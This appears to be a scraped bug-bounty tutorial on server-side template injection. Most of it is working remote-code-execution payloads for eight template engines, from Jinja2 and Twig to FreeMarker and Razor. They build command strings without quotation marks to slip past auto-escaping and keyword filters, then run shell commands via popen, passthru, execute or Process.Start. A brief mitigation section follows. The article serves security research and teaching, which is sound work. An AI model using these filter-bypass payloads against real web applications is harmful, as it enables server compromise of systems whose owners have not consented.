---
title: "Limitations are just an illusion: advanced SSTI with RCE everywhere"
author: Brumens (YesWeHack)
url: https://www.yeswehack.com/learn-bug-bounty/server-side-template-injection-exploitation
date_published: 2025-03-24
date_scraped: 2026-11-28
platform: personal-blog
disclosed_report: none
bounty: not stated
vuln_class: ssti
---

<!-- Raw scraped text below. Public reference. Candidate #06. Self-contained no-quote RCE payloads per engine + filter bypass. -->

# Advanced SSTI: RCE everywhere (YesWeHack / Brumens, Ekoparty 2024)

Goal: RCE payloads for popular engines that are COMPLETELY SELF-CONTAINED (rely only on the payload, no external HTTP params/resources), so they work in as many scenarios as possible. Many engines enable auto-escaping / HTML-escaping + strict quote filtering, making string generation hard. Without string data, RCE is much harder on some engines (Twig notably). The theme: build strings WITHOUT quotation marks using the engine's own built-in features.

## Jinja2 (Python) - index-position technique
Default engine in Flask; permits pure Python. Build the string "id" from the globals string by slicing:
`1{{self.__init__.__globals__.__str__()[1786:1788]}}` (index values vary).
`self.__init__.__globals__` = the module's full global namespace; `__str__` converts to a string; chars [1786:1788] = "id".
Full RCE running `id`:
`1{{self._TemplateReference__context.cycler.__init__.__globals__.os.popen(self.__init__.__globals__.__str__()[1786:1788]).read()}}`
(Used in YWH 'Coffee Shop' Dojo-31 CTF where all quotes filtered.)

## Mako (Python)
Used by Pyramid, Pylons. Build "id" with chr: `1${str().join(chr(i)for(i)in[105,100])}`. RCE:
`1${self.module.cache.util.os.popen(str().join(chr(i)for(i)in[105,100])).read()}`
Alt (uses `<`/`>`): `1<%import os%>${os.popen(str().join(chr(i)for(i)in[105,100])).read()}`

## Twig (PHP) - hardest (strict auto-escape, string generation hard)
Via block feature + built-in `_charset`:
`1{%block U%}id000passthru{%endblock%}{%set x=block(_charset|first)|split(000)%}{{[x|first]|map(x|last)|join}}`
Alt via `_context` (needs double-rendering):
`1{{id~passthru~_context|join|slice(2,2)|split(000)|map(_context|join|slice(5,8))}}`

## Smarty (PHP)
`chr` + `cat` modifier concatenation: `1{chr(105)|cat:chr(100)}` -> "id". RCE via passthru:
`1{{passthru(implode(Null,array_map(chr(99)|cat:chr(104)|cat:chr(114),[105,100])))}}`

## Blade (PHP/Laravel)
`chr` + `array_map` + `implode`: `1{{implode(null,array_map(chr(99).chr(104).chr(114),[105,100]))}}` -> "id". RCE:
`1{{passthru(implode(null,array_map(chr(99).chr(104).chr(114),[105,100])))}}`

## Groovy (Java/Grails)
Build strings from ASCII codes:
`1${((char)105).toString()+((char)100).toString()}` or `1${x=new String();for(i in[105,100]){x+=((char)i)}}`
RCE via `.execute().text`:
`1${x=new String();for(i in[105,100]){x+=((char)i).toString()};x.execute().text}`
No-spaces variant uses `/**/` comments.

## FreeMarker (Java; Spring, Struts) - ?lower_abc filter bypass
Discovered `?lower_abc`: converts int to spreadsheet-column letters (1->"a", 2->"b", 27->"aa"). Build restricted strings char-by-char to bypass keyword filters. RCE (encodes `freemarker.template.utility.Execute?new()("id")`):
`1${(6?lower_abc+18?lower_abc+5?lower_abc+...+5?lower_abc)?new()(9?lower_abc+4?lower_abc)}`
(`?upper_abc` for uppercase; `1.1?c[1]` for a dot.)

## Razor (.NET / ASP.NET Core) - pure C#
Build "whoami" from ints:
`1@{string x=null;int[]l={119,104,111,97,109,105};foreach(int c in l){x+=((char)c).ToString();};}@x`
Execute: `1@System.Diagnostics.Process.Start(_PROGRAM_,_COMMAND_);` (e.g. cmd.exe).

## Mitigation
Input validation/strict regex allowlist; disable/restrict functions giving access to global objects; enable auto-escaping (clear data/code boundary); patch engines/frameworks.

## Key lesson
Auto-escaping and quote filters are NOT sufficient defense. Native template features (chr, lower_abc, blocks, _charset, array_map, char casting) reconstruct arbitrary strings with no quotes/plugins. Deep knowledge of engine internals turns limitations into exploits. Credits: SCH Tech "Razor Pages SSTI & RCE", James Kettle, Hackmanit template-injection-playground.
